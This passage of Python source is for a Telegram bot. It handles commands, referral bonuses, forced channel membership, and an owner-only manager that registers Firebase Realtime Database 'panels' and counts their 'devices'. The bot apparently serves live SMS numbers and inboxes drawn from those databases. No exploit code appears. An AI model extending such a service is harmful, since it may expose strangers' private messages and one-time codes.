            state = self.access(uid)
            if not state["valid"]:
                return await self.expired(chat_id, uid)
            return await self.send(
                chat_id,
                "%s <b>MINI APP</b>\n\n<blockquote>Full console: live numbers, search, "
                "inbox, copy buttons.\nSigned in automatically for your %s.</blockquote>"
                % (pe("launch", "\U0001f680"), fmt_remaining(state["remaining"])),
                [[B("Open Mini App", webapp=app_link(uid), icon="launch")],
                 [B("Home", "home", icon="king")]])
        if text == "/mykey":
            return await self.account(chat_id, uid)
        if text == "/stats":
            return await self.send(
                chat_id,
                "%s <b>LIVE STATS</b>\n\n<blockquote>%s</blockquote>" % (
                    pe("stats2", "\U0001f4ca"), self.fleet_text()),
                [[B("Home", "home", icon="king")]])
        if text == "/admin" and self.panel.is_admin(uid):
            return await self.admin(chat_id, uid)
        if text == "/help":
            return await self.help_screen(chat_id, uid)

        # ---- no catch-all: anything that is not a command, a keyboard label
        # or an active input state stays unanswered (silence policy).
        return

    def apply_referral(self, uid, ref_raw):
        """Record who invited this user -- but DO NOT pay the bonus yet.

        The credit is released by confirm_referral() only after the invited
        user has joined every force-join channel.  This kills the old trick of
        opening a ref link, never joining, and still farming hours.
        """
        try:
            ref = int(ref_raw)
        except (TypeError, ValueError):
            return
        if not ref or ref == uid:
            return
        urec = get_user(uid)
        if not urec:
            return
        if urec.get("referred_by"):
            return
        ref_user = get_user(ref)
        if not ref_user:
            return
        upsert_user(uid, referred_by=ref, ref_confirmed=False)
        log("referral pending: %s -> %s" % (uid, ref))

    def confirm_referral(self, uid) -> bool:
        """Release the pending referral bonus once the invitee has joined all
        force-join channels.  Returns True when a bonus was just paid."""
        try:
            urec = get_user(uid) or {}
            ref = int(urec.get("referred_by") or 0)
            if not ref or ref == uid:
                return False
            if urec.get("ref_confirmed"):
                return False
            ref_user = get_user(ref)
            if not ref_user:
                return False
            refs = list(ref_user.get("refs") or [])
            upsert_user(uid, ref_confirmed=True)
            if uid in refs:
                return False
            refs.append(uid)
            upsert_user(ref, refs=refs)
            state = access_state(ref)
            if state.get("started") and not state["valid"]:
                reset_user(ref)          # a friend re-opens a fresh window
            else:
                extend_user(ref, REF_BONUS_MINUTES)
            log("referral confirmed: %s -> %s" % (uid, ref))
            try:
                asyncio.get_running_loop().create_task(self._ref_thanks(ref, uid))
            except RuntimeError:
                try:
                    run_coro(self._ref_thanks(ref, uid), timeout=15)
                except Exception:
                    pass
            except Exception:
                pass
            return True
        except Exception as exc:
            log("confirm_referral: %s" % exc)
            return False

    async def _ref_thanks(self, ref, uid):
        """Tell the referrer a bonus just landed (best effort, never raises)."""
        try:
            urec = get_user(uid) or {}
            who = (urec.get("first_name") or urec.get("username") or
                   str(uid)).strip()[:24]
            await self.send(
                int(ref),
                "%s <b>REFERRAL CONFIRMED</b>\n%s\n<blockquote>"
                "<b>%s</b> joined every channel.\n"
                "%s <b>+%d minutes</b> added to your window.</blockquote>" % (
                    pe("gift", "\U0001f381"), RULE, who,
                    pe("hour", "\u23f3"), int(REF_BONUS_MINUTES)),
                [[B("My Access", "acct", icon="hour")]])
        except Exception:
            pass

    async def on_callback(self, q: dict):
        data = q.get("data") or ""
        msg = q.get("message") or {}
        chat_id = (msg.get("chat") or {}).get("id")
        mid = msg.get("message_id")
        frm = q.get("from") or {}
        uid = frm.get("id") or 0
        await self.answer(q.get("id"), "")

        # buttons tapped inside a group are ignored (DM only) -- the spinner is
        # still cleared above so the tap never looks frozen
        if msg and str((msg.get("chat") or {}).get("type") or "private") != "private":
            return

        if data == "noop":
            return
        # ---- force-join recheck (always live, never cached)
        if data == "fj:check":
            missing = await force_join_missing(uid, force=True)
            if missing:
                names = "  ".join(str(t.get("name")) for t in missing)
                return await self.answer(
                    q.get("id"), "Not joined yet: %s" % names, alert=True)
            await self.answer(q.get("id"), "Verified \u2022 welcome!", False)
            return await self.home(chat_id, uid,
                                   name=(frm.get("first_name") or ""),
                                   edit_id=mid)
        # ---- Firebase manager
        if data == "fb" or data.startswith("fb:"):
            return await self.fb_dispatch(chat_id, uid, data, mid, q.get("id"))
        # ---- force join: a stale button must not open anything either
        if data not in ("u:checkjoin", "fj:check"):
            try:
                if await self.gate(chat_id, uid):
                    return
            except Exception as exc:
                log("gate(cb): %s" % exc)
            try:
                if await self.panel.otp.gate(chat_id, uid):
                    return
            except Exception as exc:
                log("gate(cb): %s" % exc)
        if data.startswith("rich:") and getattr(self, "rich", None):
            return await self.rich.dispatch(data, chat_id, uid, mid, q.get("id"))
        if data == "home":
            return await self.home(chat_id, uid, name=(get_user(uid).get("first_name") or ""),
                                   edit_id=mid)
        # ---- number generation / pool / live SMS are mini-app only now.
        # Any stale button still carrying one of these ids lands on one screen.
        if (data in ("gen", "smshub") or data.startswith("pl:")
                or data.startswith("dv:") or data.startswith("sms:")
                or data.startswith("mon:")):
            return await self.miniapp_only(chat_id, uid, mid)
        if data == "stopmon":
            task = self.monitors.pop(uid, None)
            if task:
                task.cancel()
            return await self.send(chat_id, "%s Monitor stopped." % pe("ok", "\u2705"),
                                   [[B("Home", "home", icon="king")]])
        if data == "acct":
            return await self.account(chat_id, uid, edit_id=mid)
        if data == "ref":
            return await self.referral(chat_id, uid, edit_id=mid)
        if data == "help":
            return await self.help_screen(chat_id, uid, edit_id=mid)

        # ---- admin console (admin_ext) + user-side extras
        if (data == "adm" or data == "menu" or data.startswith("adm:")
                or data.startswith("u:") or data.startswith("gv:")):
            return await self.panel.dispatch(data, chat_id, uid, mid, q.get("id"))


    # ------------------------------------------------------------------ gate
    async def gate(self, chat_id, uid, edit_id=None, force: bool = False) -> bool:
        """Force-join gate -- live getChatMember, cached for a few minutes.

        True  -> the join screen was shown, the caller must stop.
        False -> the user may continue.
        """
        if not uid or is_owner(uid):
            return False
        try:
            if self.panel is not None and self.panel.is_admin(uid):
                return False
        except Exception:                           # noqa: BLE001
            pass
        missing = await force_join_missing(uid, force=force)
        if not missing:
            return False
        names = ", ".join(str(t.get("name")) for t in missing) or "\u2014"
        rows = []
        for target in FORCE_JOIN_REQUIRED:
            link = target.get("link") or "https://t.me/%s" % str(
                target.get("name") or "").lstrip("@")
            rows.append([B(target.get("label") or "Join", url=link,
                           icon=("chat" if target.get("kind") == "group"
                                 else "link"), tone="success")])
        for target in [t for t in missing if t not in FORCE_JOIN_REQUIRED]:
            link = target.get("link") or ""
            if link:
                rows.append([B(target.get("label") or "Join", url=link,
                               icon="link", tone="success")])
        rows.append([B("Check Membership", "fj:check", icon="check",
                       tone="primary")])
        text = (
            "%s <b>%s \u00b7 FORCE JOIN</b>\n%s\n"
            "<blockquote>"
            "%s <b>Channel</b> \u00bb <a href=\"https://t.me/Qzezr\">@Qzezr</a>\n"
            "%s <b>Group</b>   \u00bb <a href=\"https://t.me/SmsBye\">@SmsBye</a>\n\n"
            "%s Pending: <b>%s</b>\n"
            "%s Membership is checked with <b>getChatMember</b> \u2014 join both "
            "destinations, then tap <b>Check Membership</b>."
            "</blockquote>"
        ) % (pe("lock", "\U0001f512"), BRAND.upper(), RULE,
             pe("link", "\U0001f517"), pe("chat", "\U0001f4ac"),
             pe("warn", "\u26a0\ufe0f"), names,
             pe("check", "\u2705"))
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows) or True
        await self.send(chat_id, text, rows)
        return True

    # ------------------------------------------------------- firebase manager
    def _fb_can(self, uid) -> bool:
        """Owner or authorized staff -- same rule the admin console uses."""
        try:
            if is_owner(uid):
                return True
        except Exception:                           # noqa: BLE001
            pass
        try:
            return bool(self.panel is not None and self.panel.is_admin(uid))
        except Exception:                           # noqa: BLE001
            return False

    def _fb_owner_only(self, uid) -> bool:
        try:
            return bool(is_owner(uid))
        except Exception:                           # noqa: BLE001
            return False

    def _fb_denied(self, chat_id, uid):
        return self.send(
            chat_id,
            "%s <b>OWNER ONLY</b>\n%s\n<blockquote>Firebase projects can only "
            "be added or removed by the owner.</blockquote>"
            % (pe("lock", "\U0001f512"), RULE),
            [[B("Manager", "fb", icon="gear"), B("Home", "home", icon="king")]])

    async def fb_dispatch(self, chat_id, uid, data, mid=None, cb=None):
        if cb:
            await self.answer(cb, "")
        if data != "fb" and not self._fb_can(uid):
            return await self.fb_home(chat_id, uid, edit_id=mid)
        if data == "fb":
            return await self.fb_home(chat_id, uid, edit_id=mid)
        if data == "fb:add":
            return await self.fb_add_ask(chat_id, uid, edit_id=mid)
        if data in ("fb:all", "fb:del"):
            return await self.fb_list(chat_id, uid, 0, edit_id=mid)
        if data.startswith("fb:all:"):
            return await self.fb_list(chat_id, uid, data.rsplit(":", 1)[1],
                                      edit_id=mid)
        if data.startswith("fb:rm:"):
            return await self.fb_remove(chat_id, uid, data.rsplit(":", 1)[1],
                                        edit_id=mid)
        if data == "fb:st":
            return await self.fb_status(chat_id, uid, edit_id=mid)
        if data == "fb:sync":
            return await self.fb_sync(chat_id, uid, edit_id=mid)
        return await self.fb_home(chat_id, uid, edit_id=mid)

    def _fb_stats(self) -> dict:
        nodes = load_nodes()
        health = load_health()
        healthy = 0
        for url in nodes:
            if (health.get(url, {}).get("n") or 0) > 0:
                healthy += 1
        live = sum(1 for v in (_cache.get("nodes") or {}).values() if v)
        return {"nodes": len(nodes), "healthy": healthy, "live": live,
                "devices": len(_cache.get("devices") or {}),
                "scan": _cache.get("scanned_at") or "\u2014"}

    async def fb_home(self, chat_id, uid, edit_id=None):
        if not self._fb_can(uid):
            return await self.send(
                chat_id,
                "%s <b>%s \u00b7 FIREBASE MANAGER</b>\n%s\n<blockquote>Owner "
                "and authorized staff only.</blockquote>"
                % (pe("lock", "\U0001f512"), BRAND.upper(), RULE),
                [[B("Home", "home", icon="king")]])
        s = self._fb_stats()
        text = (
            "%s <b>%s \u00b7 FIREBASE MANAGER</b>\n%s\n"
            "<blockquote>"
            "%s <b>Registered</b>  <b>%d</b> / %d\n"
            "%s <b>Healthy</b>     <b>%d</b>  \u00b7 live <b>%d</b>\n"
            "%s <b>Last scan</b>   <b>%s</b>\n"
            "%s <b>Mirror</b>      <code>%s</code>\n"
            "</blockquote>"
        ) % (pe("folder", "\U0001f5c2"), BRAND.upper(), RULE,
             pe("dir", "\U0001f52e"), s["nodes"], MAX_NODES,
             pe("green", "\U0001f7e2"), s["healthy"], s["live"],
             pe("clock", "\u23f0"), s["scan"],
             pe("sync", "\U0001f504"), (NODE_MIRROR or "\u2014"))
        rows = [
            [B("Add Firebase", "fb:add", icon="folder", tone="success"),
             B("Delete Firebase", "fb:del", icon="cross", tone="danger")],
            [B("All Firebase", "fb:all", icon="dir"),
             B("Firebase Status", "fb:st", icon="stats2")],
            [B("Mini App Sync", "fb:sync", icon="sync", tone="success")],
            [B("Admin Console", "adm", icon="gear"),
             B("Home", "home", icon="king")],
        ]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def fb_add_ask(self, chat_id, uid, edit_id=None):
        if not self._fb_can(uid):
            return await self._fb_denied(chat_id, uid)
        self.fb_wait[uid] = "fb_add"
        text = (
            "%s <b>ADD FIREBASE</b>\n%s\n"
            "<blockquote>Send the <b>Realtime Database</b> url of the project, "
            "for example:\n\n<code>https://your-project-default-rtdb."
            "firebaseio.com</code>\n\n"
            "%s Only the host is stored \u2014 no keys, no credentials, no "
            "database secret is ever asked for or printed.\n"
            "%s Send /cancel to abort.</blockquote>"
        ) % (pe("folder", "\U0001f5c2"), RULE,
             pe("lock", "\U0001f512"), pe("cross", "\u274c"))
        rows = [[B("Cancel", "fb", icon="cross")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def fb_catch(self, uid, chat_id, text) -> bool:
        stage = self.fb_wait.get(uid)
        if not stage:
            return False
        low = str(text or "").strip()
        self.fb_wait.pop(uid, None)
        if low.split("@")[0] in ("/cancel", "/start", "/menu"):
            await self.send(chat_id, "%s Cancelled." % pe("cross", "\u274c"))
            return True
        if stage == "fb_add":
            await self.fb_add_commit(chat_id, uid, low)
            return True
        return False

    async def fb_add_commit(self, chat_id, uid, raw):
        if not self._fb_can(uid):
            return await self._fb_denied(chat_id, uid)
        url = validate_firebase_url(raw)
        if not url:
            bad = ("%s <b>INVALID PROJECT ID</b>\n%s\n<blockquote>Send a plain "
                   "Realtime Database root:\n<code>https://name-default-rtdb."
                   "firebaseio.com</code>\n\nCredentials, ports, paths and "
                   "look-alike hosts are rejected.</blockquote>"
                   % (pe("cross", "\u274c"), RULE))
            return await self.send(chat_id, bad,
                                   [[B("Try Again", "fb:add", icon="folder"),
                                     B("Manager", "fb", icon="gear")]])
        nodes = load_nodes()
        if url in nodes:
            return await self.send(
                chat_id,
                "%s <b>ALREADY REGISTERED</b>\n%s\n<blockquote><code>%s</code>"
                "</blockquote>" % (pe("warn", "\u26a0\ufe0f"), RULE, url),
                [[B("All Firebase", "fb:all", icon="dir"),
                  B("Manager", "fb", icon="gear")]])
        try:
            added, total = add_nodes([url])
        except Exception as exc:                    # noqa: BLE001
            log("firebase add: %s" % str(exc)[:120])
            return await self.send(
                chat_id,
                "%s <b>ADD FAILED</b>\n%s\n<blockquote>%s</blockquote>"
                % (pe("cross", "\u274c"), RULE, str(exc)[:160]),
                [[B("Manager", "fb", icon="gear")]])
        try:
            threading.Thread(target=merge_nodes_now, args=([url],),
                             daemon=True).start()
        except Exception:                           # noqa: BLE001
            pass
        try:
            mirror_publish_nodes(force=True)
        except Exception as exc:                    # noqa: BLE001
            log("firebase mirror: %s" % str(exc)[:100])
        text = (
            "%s <b>FIREBASE ADDED</b>\n%s\n"
            "<blockquote><code>%s</code>\n\n"
            "%s new       <b>%d</b>\n"
            "%s total     <b>%d</b> / %d\n"
            "%s mirror    <b>queued</b></blockquote>"
        ) % (pe("check", "\u2705"), RULE, url,
             pe("green", "\U0001f7e2"), int(added),
             pe("dir", "\U0001f52e"), int(total), MAX_NODES,
             pe("sync", "\U0001f504"))
        return await self.send(chat_id, text,
                               [[B("Mini App Sync", "fb:sync", icon="sync",
                                   tone="success")],
                                [B("All Firebase", "fb:all", icon="dir"),
                                 B("Manager", "fb", icon="gear")]])

    async def fb_list(self, chat_id, uid, page=0, edit_id=None):
        if not self._fb_can(uid):
            return await self.fb_home(chat_id, uid, edit_id)
        nodes = load_nodes()
        health = load_health()
        per = 8
        pages = max(1, (len(nodes) + per - 1) // per)
        try:
            page = int(page or 0)
        except (TypeError, ValueError):
            page = 0
        page = max(0, min(page, pages - 1))
        rows = []
        for offset, url in enumerate(nodes[page * per:(page + 1) * per]):
            idx = page * per + offset
            n = health.get(url, {}).get("n") or 0
            rows.append([
                B("%s \u00b7 %s" % (node_label(url)[:18],
                                    ("%d dev" % n) if n else "dead"),
                  "noop", icon=("green" if n else "red")),
                B("Del", "fb:rm:%d" % idx, icon="cross", tone="danger"),
            ])
        if not nodes:
            rows.append([B("No project registered", "fb:add", icon="folder")])
        nav = []
        if page > 0:
            nav.append(B("Prev", "fb:all:%d" % (page - 1), icon="prev"))
        nav.append(B("%d / %d" % (page + 1, pages), "noop", icon="dir"))
        if page < pages - 1:
            nav.append(B("Next", "fb:all:%d" % (page + 1), icon="next"))
        rows.append(nav)
        rows.append([B("Add Firebase", "fb:add", icon="folder", tone="success"),
                     B("Manager", "fb", icon="gear"),
                     B("Home", "home", icon="king")])
        text = (
            "%s <b>ALL FIREBASE</b> \u00b7 %d\n%s\n<blockquote>"
            "%s <b>Del</b> unregisters a project (owner only).\n"
            "%s healthy <b>%d</b> \u00b7 dead <b>%d</b></blockquote>"
        ) % (pe("dir", "\U0001f52e"), len(nodes), RULE,
             pe("cross", "\u274c"), pe("green", "\U0001f7e2"),
             sum(1 for u in nodes if (health.get(u, {}).get("n") or 0) > 0),
             sum(1 for u in nodes if not (health.get(u, {}).get("n") or 0)))
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def fb_remove(self, chat_id, uid, idx, edit_id=None):
        if not self._fb_owner_only(uid):
            return await self._fb_denied(chat_id, uid)
        nodes = load_nodes()
        try:
            url = nodes[int(idx)]
        except (TypeError, ValueError, IndexError):
            return await self.send(
                chat_id,
                "%s <b>ENTRY NOT FOUND</b>\n%s\n<blockquote>The list changed "
                "\u2014 open it again.</blockquote>" % (pe("warn", "\u26a0\ufe0f"),
                                                        RULE),
                [[B("All Firebase", "fb:all", icon="dir")]])
        ok = False
        try:
            ok = remove_node(url)
        except Exception as exc:                    # noqa: BLE001
            log("firebase remove: %s" % str(exc)[:120])
        try:
            mirror_publish_nodes(force=True)
        except Exception as exc:                    # noqa: BLE001
            log("firebase mirror: %s" % str(exc)[:100])
        text = (
            "%s <b>%s</b>\n%s\n<blockquote><code>%s</code>\n\n"
            "%s total <b>%d</b>\n%s mirror <b>queued</b></blockquote>"
        ) % (pe("cross" if ok else "warn",
                "\u274c" if ok else "\u26a0\ufe0f"),
             "FIREBASE REMOVED" if ok else "COULD NOT REMOVE", RULE, url,
             pe("dir", "\U0001f52e"), len(load_nodes()),
             pe("sync", "\U0001f504"))
        return await self.send(chat_id, text,
                               [[B("All Firebase", "fb:all", icon="dir"),
                                 B("Manager", "fb", icon="gear")]])

    async def fb_status(self, chat_id, uid, edit_id=None):
        if not self._fb_can(uid):
            return await self.fb_home(chat_id, uid, edit_id)
        s = self._fb_stats()
        nodes = load_nodes()
        health = load_health()
        dead = [u for u in nodes if not (health.get(u, {}).get("n") or 0)]
        sample = "\n".join("\u2022 <code>%s</code>" % node_label(u)
                           for u in dead[:5])
        text = (
            "%s <b>FIREBASE STATUS</b>\n%s\n"
            "<blockquote>"
            "%s registered   <b>%d</b>\n"
            "%s healthy      <b>%d</b>\n"
            "%s dead         <b>%d</b>\n"
            "%s live panels  <b>%d</b>\n"
            "%s devices      <b>%d</b>\n"
            "%s last scan    <b>%s</b>\n"
            "%s key mirror   <code>%s</code>\n"
            "%s node mirror  <code>%s</code>\n"
            "</blockquote>"
        ) % (pe("stats2", "\U0001f4c8"), RULE,
             pe("dir", "\U0001f52e"), s["nodes"],
             pe("green", "\U0001f7e2"), s["healthy"],
             pe("red", "\U0001f534"), len(dead),
             pe("nodes", "\U0001f5c2"), s["live"],
             pe("mobile", "\U0001f4f1"), s["devices"],
             pe("clock", "\u23f0"), s["scan"],
             pe("key", "\U0001f511"), (KEY_MIRROR or "\u2014"),
             pe("sync", "\U0001f504"), (NODE_MIRROR or "\u2014"))
        if sample:
            text += "\n\n%s <b>dead sample</b>\n%s" % (pe("cross", "\u274c"),
                                                          sample)
        rows = [[B("Rescan Now", "adm:scan", icon="sync", tone="success"),
                 B("Mini App Sync", "fb:sync", icon="sync", tone="success")],
                [B("All Firebase", "fb:all", icon="dir"),
                 B("Manager", "fb", icon="gear")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def fb_sync(self, chat_id, uid, edit_id=None):
        if not self._fb_can(uid):
            return await self.fb_home(chat_id, uid, edit_id)
        nodes = load_nodes()
        ok = False
        try:
            ok = mirror_publish_nodes(force=True, wait=True)
        except Exception as exc:                    # noqa: BLE001
            log("fb sync publish: %s" % str(exc)[:100])
        try:
            threading.Thread(target=mirror_backfill, daemon=True).start()
        except Exception:                           # noqa: BLE001
            pass
        text = (
            "%s <b>MINI APP SYNC</b>\n%s\n"
            "<blockquote>"
            "%s projects pushed  <b>%d</b>\n"
            "%s node mirror      <code>%s</code>\n"
            "%s key mirror       <code>%s</code>\n"
            "%s result           <b>%s</b>\n\n"
            "The static Mini App merges this list on its next poll \u2014 no "
            "rebuild, no redeploy.</blockquote>"
        ) % (pe("sync", "\U0001f504"), RULE,
             pe("dir", "\U0001f52e"), len(nodes),
             pe("sync", "\U0001f504"), (NODE_MIRROR or "\u2014"),
             pe("key", "\U0001f511"), (KEY_MIRROR or "\u2014"),
             pe("check", "\u2705"), ("sent" if ok else "queued"))
        rows = [[B("Status", "fb:st", icon="stats2"),
                 B("All Firebase", "fb:all", icon="dir")],
                [B("Manager", "fb", icon="gear"),
                 B("Home", "home", icon="king")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    # ------------------------------------------------------------ loop
    async def run(self):
        global BOT_USERNAME
        while True:
            me = await tg("getMe")
            if me.get("ok"):
                break
            log("telegram unreachable (%s), retrying in 15s"
                % str(me.get("description"))[:80])
            await asyncio.sleep(15)
        self.me = me["result"]
        BOT_USERNAME = self.me.get("username") or DEFAULT_BOT_USERNAME
        _write_json(os.path.join(DATA_DIR, "bot.json"), {"username": BOT_USERNAME})
        log("bot online as @%s" % BOT_USERNAME)
        # premium-emoji validation costs a handful of network round trips --
        # run it alongside the poll loop instead of in front of it, otherwise
        # the bot ignores every user for the first couple of seconds
        async def _premium_probe():
            try:
                await probe_premium(OWNER_ID)
            except Exception as exc:
                log("premium probe skipped: %s" % exc)
        asyncio.create_task(_premium_probe())
        try:
            await tg("deleteWebhook", drop_pending_updates=False)
        except Exception:
            pass
        await tg("setMyCommands", commands=[
            {"command": "start", "description": "Main menu"},
            {"command": "app", "description": "Open app"},
            {"command": "mykey", "description": "My access key"},
            {"command": "stats", "description": "Live pool stats"},
            {"command": "help", "description": "How to use the bot"},
        ])
        if OWNER_ID:
            try:
                await tg("setMyCommands",
                         scope={"type": "chat", "chat_id": int(OWNER_ID)},
                         commands=[
                             {"command": "start", "description": "Main menu"},
                             {"command": "app", "description": "Open app"},
                             {"command": "firebase",
                              "description": "Firebase manager"},
                             {"command": "admin",
                              "description": "Admin console"},
                             {"command": "mykey",
                              "description": "My access key"},
                             {"command": "stats",
                              "description": "Live pool stats"},
                         ])
            except Exception as exc:
                log("owner commands skipped: %s" % str(exc)[:80])
        # 鈽� menu button (native MenuButtonWebApp, not a text button):
        # "Open App" -> the Mini App short link, with the direct web url as
        # the fallback in case a client rejects the t.me form.
        _menu_urls = []
        _oa = open_app_url()
        if _oa.startswith("https://"):
            _menu_urls.append(_oa)
        _u = webapp_url()
        if _u.startswith("https://"):
            _menu_urls.append("%s/?v=%s" % (_u.rstrip("/"), APP_VERSION)
                              if not _u.endswith(".html")
                              else "%s?v=%s" % (_u, APP_VERSION))
        for _url in _menu_urls:
            try:
                _res = await tg("setChatMenuButton", menu_button={
                    "type": "web_app", "text": "Open App",
                    "web_app": {"url": _url}})
                if _res.get("ok"):
                    log("menu button: Open App -> %s" % _url)
                    break
                log("menu button rejected (%s): %s"
                    % (_url, str(_res.get("description"))[:90]))
            except Exception as exc:
                log("menu button skipped: %s" % str(exc)[:90])
        # ---- concurrent dispatch -------------------------------------
        # One slow handler (a live getChatMember, a 400-message broadcast, a
        # panel fetch) used to stall every queued update behind it.  Updates
        # now run in parallel, but the *same chat* stays serialised so a
        # user's taps still land in order.
        _sem = asyncio.Semaphore(UPDATE_CONCURRENCY)
        _chat_locks: dict[int, asyncio.Lock] = {}

        async def _one(u: dict):
            cid = _update_chat(u)
            if not cid:
                async with _sem:
                    await self.handle_update(u)
                return
            lock = _chat_locks.get(cid)
            if lock is None:
                if len(_chat_locks) > 4000:
                    _chat_locks.clear()
                lock = _chat_locks[cid] = asyncio.Lock()
            # lock first, then the global slot: the same chat is strictly
            # ordered (task creation order == tap order)
            async with lock:
                async with _sem:
                    await self.handle_update(u)

        while self.running:
            res = await tg("getUpdates", offset=self.offset + 1, timeout=25,
                           allowed_updates=["message", "callback_query",
                                            "pre_checkout_query",
                                            "chat_join_request", "channel_post"])
            if not res.get("ok"):
                await asyncio.sleep(3)
                continue
            for u in res.get("result") or []:
                self.offset = max(self.offset, u.get("update_id", 0))
                task = asyncio.create_task(_one(u))
                _inflight.add(task)
                task.add_done_callback(_inflight.discard)


def find_key_by_user(uid: int) -> dict | None:
    for rec in load_keys().values():
        if int(rec.get("user_id") or 0) == int(uid) and not rec.get("revoked"):
            return rec
    return None


_NODE_IDX = {"sig": None, "map": {}}


def _node_index() -> dict:
    """id -> url, rebuilt only when nodes.json actually changes.

    node_url() used to sha1 every one of ~20k panels per call, and the live
    monitor calls it in a loop.
    """
    try:
        sig = os.stat(NODES_FILE).st_mtime_ns
    except OSError:
        sig = 0
    if _NODE_IDX["sig"] != sig or not _NODE_IDX["map"]:
        _NODE_IDX["map"] = {node_id(u): u for u in load_nodes()}
        _NODE_IDX["sig"] = sig
    return _NODE_IDX["map"]


def node_url(nid: str) -> str | None:
    return _node_index().get(str(nid or ""))


def ref_link(uid: int) -> str:
    uname = BOT_USERNAME or "your_bot"
    return "https://t.me/%s?start=ref_%d" % (uname, uid)


def webapp_url() -> str:
    """Public https url of the mini app."""
    if MINIAPP_URL:
        return MINIAPP_URL
    if WEBAPP_URL:
        return WEBAPP_URL
    if PUBLIC_URL:
        return PUBLIC_URL
    return ""


_OPEN_APP_RE = re.compile(r"^https?://t\.me/([^/?#]+)/([^/?#]+)", re.I)


def open_app_url() -> str:
    """The 鈽� menu-button Mini App link, pinned to THIS bot's username.

    The configured short link can name a different bot (a typo, or the older
    `...Bot` handle while this token belongs to the bot without it).  A
    t.me/<bot>/<app> link opens the app that lives on the *named* bot, so the
    username is always taken from getMe and only the app short-name is kept
    from the configured url.
    """
    name = ""
    m = _OPEN_APP_RE.match(OPEN_APP_URL or "")
    if m:
        name = m.group(2)
    user = (BOT_USERNAME or "").strip().lstrip("@")
    if name and user:
        return "https://t.me/%s/%s" % (user, name)
    return OPEN_APP_URL if (OPEN_APP_URL or "").startswith("https://") else ""


def app_link(uid: int) -> str:
    """Mini app url with the signed key baked in 鈥� the user taps once."""
    base = webapp_url()
    if not base:
        return ""
    token = current_key(int(uid))
    q = quote(token, safe="")
    # `v` is the build stamp: Telegram's in-app browser happily serves an old
    # copy of index.html from its cache for days.  A changing query string is
    # the only reliable way to force it to fetch the current build -- it was
    # the reason a freshly added panel never showed up on the owner's phone.
    if base.endswith(".html"):
        return "%s?v=%s&k=%s" % (base, APP_VERSION, q)
    return "%s/?v=%s&k=%s" % (base.rstrip("/"), APP_VERSION, q)


# ==============================================================================
#  FORCE-JOIN  (channel @Qzezr + group @SmsBye, pinned by the owner)
#  Nothing here is trusted from the client: access opens only when Telegram
#  itself answers getChatMember with member / administrator / creator.  Tapping
#  a Join button just opens the chat -- the Check Membership button is what
#  re-runs the live check.
#  The owner and authorized staff are never gated.
# ==============================================================================
FORCE_JOIN_REQUIRED: list[dict] = [
    {"kind": "channel", "name": "@Qzezr", "id": -1002277863913,
     "link": "https://t.me/Qzezr", "label": "Join Channel"},
    {"kind": "group", "name": "@SmsBye", "id": -1002739361650,
     "link": "https://t.me/SmsBye", "label": "Join Group"},
]
FORCE_JOIN_TTL = int(os.environ.get("FORCE_JOIN_TTL", "900"))
FORCE_JOIN_RECHECK = int(os.environ.get("FORCE_JOIN_RECHECK", "30"))
_JOINED_STATES = ("creator", "administrator", "member")
_FJ_CACHE: dict[int, tuple] = {}
_FJ_LOCK = threading.Lock()


def _fj_key(target: dict) -> str:
    return str(target.get("id") or target.get("name") or "")


def force_join_db() -> list[dict]:
    """Extra force-join chats the admin added in the console (panel.db)."""
    db = os.path.join(DATA_DIR, "panel.db")
    if not os.path.isfile(db):
        return []
    try:
        con = sqlite3.connect(db, timeout=5)
        try:
            rows = con.execute("SELECT cid, title FROM channels").fetchall()
        finally:
            con.close()
    except Exception as exc:                        # noqa: BLE001
        log("force-join db read: %s" % str(exc)[:80])
        return []
    seen = {_fj_key(t) for t in FORCE_JOIN_REQUIRED}
    seen |= {str(t.get("name") or "") for t in FORCE_JOIN_REQUIRED}
    out: list[dict] = []
    for cid, title in rows or []:
        cid = str(cid or "").strip()
        if not cid or cid in seen:
            continue
        seen.add(cid)
        target = {"kind": "channel", "name": cid, "id": cid,
                  "link": "", "label": "Join"}
        try:
            target["id"] = int(cid)
        except ValueError:
            target["link"] = "https://t.me/%s" % cid.lstrip("@")
        if title:
            target["label"] = "Join"
        out.append(target)
    return out


def force_join_all() -> list[dict]:
    return [dict(t) for t in FORCE_JOIN_REQUIRED] + force_join_db()


async def _fj_check(target: dict, uid: int):
    """True = joined, False = not joined, None = cannot verify (never blocks)."""
    chat = target.get("id") or target.get("name")
    try:
        res = await tg("getChatMember", chat_id=chat, user_id=int(uid))
    except Exception as exc:                        # noqa: BLE001
        log("force-join check failed (%s): %s" % (chat, str(exc)[:80]))
        return None
    if res.get("ok"):
        body = res.get("result") or {}
        state = str(body.get("status") or "").lower()
        if state in _JOINED_STATES:
            return True
        if state == "restricted":
            return bool(body.get("is_member"))
        return False
    desc = str(res.get("description") or "").lower()
    for token in ("user not found", "participant_id_invalid",
                  "user_id_invalid", "user is not a member"):
        if token in desc:
            return False
    # chat not found / bot kicked / no admin rights -> cannot verify: let the
    # user through instead of locking everybody out of the bot
    log("force-join unverifiable (%s): %s" % (chat, desc[:80]))
    return None


async def force_join_missing(uid: int, force: bool = False) -> list:
    uid = int(uid or 0)
    if not uid:
        return []
    targets = force_join_all()
    now = time.time()
    with _FJ_LOCK:
        hit = _FJ_CACHE.get(uid)
        if hit and not force:
            age = now - hit[0]
            ids = set(hit[1])
            # a "joined" answer is good for longer; a "not joined" one is
            # re-checked quickly so the screen clears right after the join
            ttl = FORCE_JOIN_TTL if not ids else FORCE_JOIN_RECHECK
            if age < ttl:
                return [t for t in targets if _fj_key(t) in ids]
    results = await asyncio.gather(*[_fj_check(t, uid) for t in targets])
    missing = [t for t, ok in zip(targets, results) if ok is False]
    with _FJ_LOCK:
        if len(_FJ_CACHE) > 20000:
            _FJ_CACHE.clear()
        _FJ_CACHE[uid] = (now, {_fj_key(t) for t in missing})
    return missing


def force_join_seed() -> None:
    """Mirror the two pinned chats into the console's FORCE-JOIN list once."""
    db = os.path.join(DATA_DIR, "panel.db")
    if not os.path.isfile(db):
        return
